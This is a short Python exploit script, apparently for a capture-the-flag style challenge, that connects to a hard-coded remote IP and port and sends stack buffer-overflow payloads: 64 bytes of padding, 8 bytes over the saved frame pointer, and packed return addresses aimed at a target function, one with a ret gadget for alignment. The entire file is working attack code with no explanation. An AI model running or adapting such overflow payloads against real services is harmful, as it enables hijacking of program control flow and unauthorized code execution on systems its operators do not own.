import socket, struct, time, sys

HOST = '34.100.195.217'
PORT = 5000

def attempt(payload, label, first=b'hello'):
    s = socket.create_connection((HOST, PORT), timeout=5)
    s.settimeout(2)
    data = b''
    try:
        data += s.recv(4096)
        s.sendall(first + b'\n')
        time.sleep(0.1)
        data += s.recv(4096)
        s.sendall(payload + b'\n')
        time.sleep(0.2)
        while True:
            chunk = s.recv(4096)
            if not chunk:
                break
            data += chunk
    except Exception as e:
        data += ('<EXC:%s>' % e).encode()
    finally:
        s.close()
    print(label, '=>', repr(data))
    return data

# 1: short second input
attempt(b'test', 'short')
# 2: 64 + 8 bytes only
attempt(b'A' * 72, '72A')
# 3: overwrite ret with direct p
attempt(b'A' * 64 + b'B' * 8 + struct.pack('<Q', 0x1169), 'direct_p')
# 4: ret gadget + p
attempt(b'A' * 64 + b'B' * 8 + struct.pack('<Q', 0x101a) + struct.pack('<Q', 0x1169), 'ret_p')
